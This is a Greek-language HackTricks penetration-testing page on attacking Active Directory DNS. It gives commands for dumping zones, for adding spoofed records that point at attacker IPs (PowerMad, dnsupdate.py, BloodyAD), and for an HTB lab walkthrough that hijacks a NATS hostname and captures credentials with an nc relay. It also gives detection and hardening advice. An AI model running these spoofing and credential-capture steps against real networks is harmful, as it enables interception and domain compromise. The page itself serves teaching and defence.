# <span class="translation-source-anchor" id="ad-dns-records"></span>Εγγραφές DNS του AD

{{#include ../../banners/hacktricks-training.md}}

Από προεπιλογή, **κάθε χρήστης** στο Active Directory μπορεί να **απαριθμήσει όλες τις εγγραφές DNS** στις ζώνες DNS του τομέα ή του δάσους, όπως σε μια μεταφορά ζώνης (οι χρήστες μπορούν να παραθέσουν τα θυγατρικά αντικείμενα μιας ζώνης DNS σε περιβάλλον AD).

Το εργαλείο [**adidnsdump**](https://github.com/dirkjanm/adidnsdump) επιτρέπει την **απαρίθμηση** και την **εξαγωγή** **όλων των εγγραφών DNS** στη ζώνη για σκοπούς αναγνώρισης εσωτερικών δικτύων.<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/dirkjanm/adidnsdump
cd adidnsdump
pip install .

# Enumerate the default zone and resolve the "hidden" records
adidnsdump -u domain_name\\username ldap://10.10.10.10 -r

# Quickly list every zone (DomainDnsZones, ForestDnsZones, legacy zones,…)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --print-zones

# Dump a specific zone (e.g. ForestDnsZones)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --zone _msdcs.domain.local -r

cat records.csv
```

>  Το adidnsdump v1.4.0 (Απρίλιος 2025) προσθέτει έξοδο JSON/Greppable (`--json`), επίλυση DNS πολλαπλών νημάτων και υποστήριξη TLS 1.2/1.3 κατά τη σύνδεση μέσω LDAPS  

Για περισσότερες πληροφορίες, διαβάστε [https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="creating--modifying-records-adidns-spoofing"></span>Δημιουργία / τροποποίηση εγγραφών (πλαστογράφηση ADIDNS)

Επειδή η ομάδα **Authenticated Users** έχει από προεπιλογή δικαίωμα **Create Child** στο DACL της ζώνης, οποιοσδήποτε λογαριασμός τομέα (ή υπολογιστή) μπορεί να καταχωρίσει πρόσθετες εγγραφές. Αυτό μπορεί να χρησιμοποιηθεί για ανακατεύθυνση κίνησης, εξαναγκασμό αναμετάδοσης NTLM ή ακόμη και πλήρη παραβίαση του τομέα.

### PowerMad / Invoke-DNSUpdate (PowerShell)

```powershell
Import-Module .\Powermad.ps1

# Add A record evil.domain.local → attacker IP
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Verbose

# Delete it when done
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Delete -Verbose
```

### <span class="translation-source-anchor" id="impacket--dnsupdatepy--python"></span>Impacket – dnsupdate.py (Python)

```bash
# add/replace an A record via secure dynamic-update
python3 dnsupdate.py -u 'DOMAIN/user:Passw0rd!' -dc-ip 10.10.10.10 -action add -record evil.domain.local -type A -data 10.10.14.37
```

*(το dnsupdate.py περιλαμβάνεται στο Impacket ≥0.12.0)*

### BloodyAD

```bash
bloodyAD -u DOMAIN\\user -p 'Passw0rd!' --host 10.10.10.10 dns add A evil 10.10.14.37
```

---

## <span class="translation-source-anchor" id="common-attack-primitives"></span>Συνήθεις τεχνικές επίθεσης

1. **Εγγραφή wildcard** – `*.<zone>` μετατρέπει τον διακομιστή DNS του AD σε αποκρίτη σε όλη την επιχείρηση, παρόμοιο με την πλαστογράφηση LLMNR/NBNS. Μπορεί να γίνει κατάχρηση για την υποκλοπή κατακερματισμών NTLM ή την αναμετάδοσή τους στο LDAP/SMB. (Απαιτείται να είναι απενεργοποιημένη η αναζήτηση WINS.)<sup>[[1]](#references)</sup>    
2. **Υφαρπαγή WPAD** – προσθέστε `wpad` (ή μια εγγραφή **NS** που δείχνει σε υπολογιστή του επιτιθέμενου, για παράκαμψη της Global-Query-Block-List) και διαμεσολαβήστε διαφανώς τα εξερχόμενα αιτήματα HTTP για να υποκλέψετε διαπιστευτήρια. Η Microsoft διόρθωσε τις παρακάμψεις wildcard/DNAME (CVE-2018-8320), αλλά οι **εγγραφές NS εξακολουθούν να λειτουργούν**.<sup>[[1]](#references)</sup>    
3. **Κατάληψη παρωχημένης εγγραφής** – διεκδικήστε τη διεύθυνση IP που ανήκε προηγουμένως σε έναν σταθμό εργασίας· η αντίστοιχη εγγραφή DNS θα εξακολουθήσει να επιλύεται, επιτρέποντας επιθέσεις delegation περιορισμένης εμβέλειας βάσει πόρων ή Shadow Credentials χωρίς να αγγίξετε καθόλου το DNS.    
4. **Πλαστογράφηση DHCP → DNS** – σε μια προεπιλεγμένη ανάπτυξη Windows DHCP+DNS, ένας μη πιστοποιημένος επιτιθέμενος στο ίδιο υποδίκτυο μπορεί να αντικαταστήσει οποιαδήποτε υπάρχουσα εγγραφή A (συμπεριλαμβανομένων των ελεγκτών τομέα) στέλνοντας πλαστογραφημένα αιτήματα DHCP που ενεργοποιούν δυναμικές ενημερώσεις DNS (Akamai «DDSpoof», 2023).  Αυτό επιτρέπει επίθεση man-in-the-middle κατά Kerberos/LDAP και μπορεί να οδηγήσει σε πλήρη κατάληψη του τομέα.<sup>[[2]](#references)</sup>    
5. **Certifried (CVE-2022-26923)** – αλλάξτε το `dNSHostName` ενός λογαριασμού υπολογιστή που ελέγχετε, καταχωρίστε μια αντίστοιχη εγγραφή A και, στη συνέχεια, ζητήστε πιστοποιητικό για αυτό το όνομα, ώστε να υποδυθείτε τον DC. Εργαλεία όπως τα **Certipy** ή **BloodyAD** αυτοματοποιούν πλήρως τη διαδικασία.  

Μια εγγραφή DNS AD με [σειριοποιημένες πληροφορίες στόχου](../ntlm/README.md#ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073) μπορεί να αποτελεί μέρος μιας υπό όρους αλυσίδας αναμετάδοσης: ο καλών χρειάζεται δικαιώματα δημιουργίας εγγραφών, μια διαδρομή εξαναγκασμού που προκαλεί τον υπολογιστή-στόχο να πιστοποιηθεί με αυτό το όνομα, καθώς και έναν προορισμό αναμετάδοσης που αποδέχεται την πιστοποίηση που προκύπτει. Αξιολογήστε ξεχωριστά το πρωτόκολλο προορισμού· η υπογραφή SMB στην εισερχόμενη σύνδεση δεν αρκεί από μόνη της για να διαπιστωθεί αν ένας προορισμός HTTPS WinRM αποδέχεται την αναμετάδοση. Το επίπεδο ενημερώσεων κώδικα, ο χειρισμός ονομάτων, η Extended Protection και η διαμόρφωση της υπηρεσίας μπορούν να αλλάξουν το αποτέλεσμα.

---

### <span class="translation-source-anchor" id="internal-service-hijacking-via-stale-dynamic-records-nats-case-study"></span>Υφαρπαγή εσωτερικών υπηρεσιών μέσω παρωχημένων δυναμικών εγγραφών (μελέτη περίπτωσης NATS)

Όταν οι δυναμικές ενημερώσεις παραμένουν διαθέσιμες σε όλους τους πιστοποιημένους χρήστες, **ένα όνομα υπηρεσίας του οποίου η εγγραφή έχει καταργηθεί μπορεί να καταχωριστεί ξανά και να δείχνει σε υποδομή του επιτιθέμενου**. Στο Mirage HTB DC, το όνομα κεντρικού υπολογιστή `nats-svc.mirage.htb` έμεινε εκτεθειμένο μετά την εκκαθάριση DNS, οπότε οποιοσδήποτε χρήστης με χαμηλά προνόμια μπορούσε να:<sup>[[3]](#references)</sup>

1. **Επιβεβαιώσει ότι η εγγραφή απουσιάζει** και να μάθει το SOA με `dig`:

```bash
dig @dc01.mirage.htb nats-svc.mirage.htb
```

2. **Δημιουργήσει ξανά την εγγραφή** ώστε να δείχνει σε εξωτερική διεπαφή/VPN που ελέγχει:

```bash
nsupdate
> server 10.10.11.78
> update add nats-svc.mirage.htb 300 A 10.10.14.2
> send
```

3. **Υποδυθεί την υπηρεσία απλού κειμένου**. Οι πελάτες NATS αναμένουν να λάβουν ένα μήνυμα `INFO { ... }` πριν στείλουν διαπιστευτήρια, οπότε αρκεί η αντιγραφή ενός νόμιμου μηνύματος από τον πραγματικό broker για την υποκλοπή μυστικών:

```bash
# Capture a single INFO line from the real service and replay it to victims
nc 10.10.11.78 4222 | head -1 | nc -lnvp 4222
```

Κάθε πελάτης που επιλύει το παραβιασμένο όνομα θα διαρρεύσει αμέσως το πλαίσιο JSON `CONNECT` (συμπεριλαμβανομένων των `"user"`/`"pass"`) στον ακροατή. Η εκτέλεση του επίσημου δυαδικού αρχείου `nats-server -V` στον υπολογιστή του επιτιθέμενου, η απενεργοποίηση της απόκρυψης στοιχείων από τα αρχεία καταγραφής ή απλώς η παρακολούθηση της σύνδεσης με το Wireshark αποκαλύπτει τα ίδια διαπιστευτήρια απλού κειμένου, επειδή το TLS ήταν προαιρετικό.

4. **Αξιοποιήστε τα διαπιστευτήρια που υποκλάπηκαν** – στο Mirage, ο κλεμμένος λογαριασμός NATS παρείχε πρόσβαση στο JetStream, όπου αποκαλύφθηκαν ιστορικά συμβάντα ελέγχου ταυτότητας με επαναχρησιμοποιήσιμα ονόματα χρήστη/κωδικούς πρόσβασης AD.

Αυτό το μοτίβο ισχύει για κάθε υπηρεσία ενσωματωμένη στο AD που βασίζεται σε μη ασφαλείς χειραψίες TCP (API HTTP, RPC, MQTT κ.λπ.): μόλις παραβιαστεί η εγγραφή DNS, ο επιτιθέμενος γίνεται η υπηρεσία.
Για την απαρίθμηση από την πλευρά του broker και τη ροή εργασίας διατηρημένων μηνυμάτων, δείτε το [Δοκιμές διείσδυσης NATS / JetStream](../../network-services-pentesting/4222-pentesting-nats.md).

---

## <span class="translation-source-anchor" id="detection--hardening"></span>Ανίχνευση και ενίσχυση ασφάλειας

* Απαγορεύστε στους **Πιστοποιημένους χρήστες** το δικαίωμα *Δημιουργία όλων των θυγατρικών αντικειμένων* σε ευαίσθητες ζώνες και αναθέστε τις δυναμικές ενημερώσεις σε αποκλειστικό λογαριασμό που χρησιμοποιείται από το DHCP.
* Αν απαιτούνται δυναμικές ενημερώσεις, ορίστε τη ζώνη σε **Secure-only** και ενεργοποιήστε την **Name Protection** στο DHCP, ώστε μόνο το αντικείμενο υπολογιστή του κατόχου να μπορεί να αντικαταστήσει τη δική του εγγραφή.
* Παρακολουθείτε τα αναγνωριστικά συμβάντων DNS Server 257/252 (δυναμική ενημέρωση), 770 (μεταφορά ζώνης) και τις εγγραφές LDAP στο `CN=MicrosoftDNS,DC=DomainDnsZones`.
* Αποκλείστε επικίνδυνα ονόματα (`wpad`, `isatap`, `*`) με μια σκόπιμα ακίνδυνη εγγραφή ή μέσω της Global Query Block List.
* Διατηρείτε ενημερωμένους τους διακομιστές DNS – για παράδειγμα, τα σφάλματα RCE CVE-2024-26224 και CVE-2024-26231 έφτασαν σε **CVSS 9.8** και μπορούν να αξιοποιηθούν εξ αποστάσεως εναντίον ελεγκτών τομέα.  



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [ADIDNS ξανά – WPAD, GQBL και άλλα](https://www.netspi.com/blog/technical-blog/network-pentesting/adidns-revisited/) (2018, εξακολουθεί να αποτελεί την de facto αναφορά για επιθέσεις wildcard/WPAD)
- [2] [Πλαστογράφηση εγγραφών DNS μέσω κατάχρησης δυναμικών ενημερώσεων DNS του DHCP](https://www.akamai.com/blog/security-research/spoofing-dns-by-abusing-dhcp) (Δεκ. 2023)
- [3] [HackTheBox Mirage: Συνδυασμός διαρροών NFS, κατάχρησης δυναμικού DNS, κλοπής διαπιστευτηρίων NATS, μυστικών JetStream και Kerberoasting](https://0xdf.gitlab.io/2025/11/22/htb-mirage.html)
- [4] [Είσοδος στη ζώνη: απόρριψη του DNS του Active Directory με το adidnsdump](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)
{{#include ../../banners/hacktricks-training.md}}
